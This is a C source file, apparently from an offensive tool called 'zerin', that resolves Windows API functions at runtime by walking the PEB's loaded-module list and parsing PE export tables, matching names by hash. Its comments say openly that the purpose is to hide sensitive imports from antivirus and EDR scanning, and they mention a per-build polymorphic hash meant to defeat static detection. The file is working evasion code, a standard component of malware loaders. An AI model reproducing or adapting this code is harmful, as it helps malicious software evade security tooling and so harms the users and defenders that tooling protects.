#include "zerin.h"

#ifdef _WIN32

#include <winternl.h>

// ============================================================================
// Runtime API resolution via PEB walking + hash matching
//
// Instead of importing sensitive APIs through the IAT (which AV/EDR tools
// scan), we resolve function pointers at runtime by:
// 1. Walking the Process Environment Block (PEB) to find loaded modules
// 2. Parsing each module's PE export table
// 3. Matching function names via hash comparison
//
// Hash algorithm is now a static inline from poly_hash.h (generated per build).
// This avoids static detection of suspicious imports.
// ============================================================================

// Walk the PEB's InMemoryOrderModuleList to find a loaded module by name hash.
void *get_module_by_hash(uint32_t hash) {
#if defined(_MSC_VER) || defined(__MINGW32__)
    // Access PEB via TEB (Thread Environment Block)
    // On x64: TEB is at GS:[0x30], PEB is at TEB+0x60
    // On x86: TEB is at FS:[0x18], PEB is at TEB+0x30
    PEB *peb;
    PEB_LDR_DATA *ldr;
    LIST_ENTRY *head;
    LIST_ENTRY *current;

#ifdef _WIN64
    peb = (PEB *)__readgsqword(0x60);
#else
    peb = (PEB *)__readfsdword(0x30);
#endif

    if (!peb || !peb->Ldr) return NULL;
    ldr = peb->Ldr;
    head = &ldr->InMemoryOrderModuleList;
    current = head->Flink;

    while (current != head) {
        LDR_DATA_TABLE_ENTRY *entry = CONTAINING_RECORD(
            current, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);

        if (entry->FullDllName.Buffer && entry->FullDllName.Length > 0) {
            // Hash just the filename portion (after last backslash)
            wchar_t *name = entry->FullDllName.Buffer;
            USHORT name_len = entry->FullDllName.Length / sizeof(wchar_t);
            wchar_t *last_slash = name;
            USHORT i;

            for (i = 0; i < name_len; i++) {
                if (name[i] == L'\\' || name[i] == L'/') {
                    last_slash = &name[i + 1];
                }
            }
            size_t fname_len = (size_t)(name_len - (last_slash - name));

            if (hash_wide_lower(last_slash, fname_len) == hash) {
                return entry->DllBase;
            }
        }
        current = current->Flink;
    }
#endif
    return NULL;
}

// Parse a PE module's export table to find a function by name hash.
FARPROC resolve_api(uint32_t module_hash, uint32_t func_hash) {
    uint8_t *base = (uint8_t *)get_module_by_hash(module_hash);
    IMAGE_DOS_HEADER *dos;
    IMAGE_NT_HEADERS *nt;
    IMAGE_EXPORT_DIRECTORY *exports;
    DWORD *names;
    WORD *ordinals;
    DWORD *functions;
    DWORD i;

    if (!base) return NULL;

    dos = (IMAGE_DOS_HEADER *)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;

    nt = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;

    // Get export directory
    DWORD export_rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    DWORD export_size = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    if (export_rva == 0) return NULL;

    exports = (IMAGE_EXPORT_DIRECTORY *)(base + export_rva);
    names     = (DWORD *)(base + exports->AddressOfNames);
    ordinals  = (WORD  *)(base + exports->AddressOfNameOrdinals);
    functions = (DWORD *)(base + exports->AddressOfFunctions);

    for (i = 0; i < exports->NumberOfNames; i++) {
        const char *func_name = (const char *)(base + names[i]);
        if (hash_api(func_name) == func_hash) {
            // Check if this is a forwarded export (RVA within export directory)
            DWORD func_rva = functions[ordinals[i]];
            if (func_rva >= export_rva &&
                func_rva < export_rva + export_size) {
                continue;  // Skip forwarded exports
            }
            return (FARPROC)(base + func_rva);
        }
    }

    return NULL;
}

#endif // _WIN32
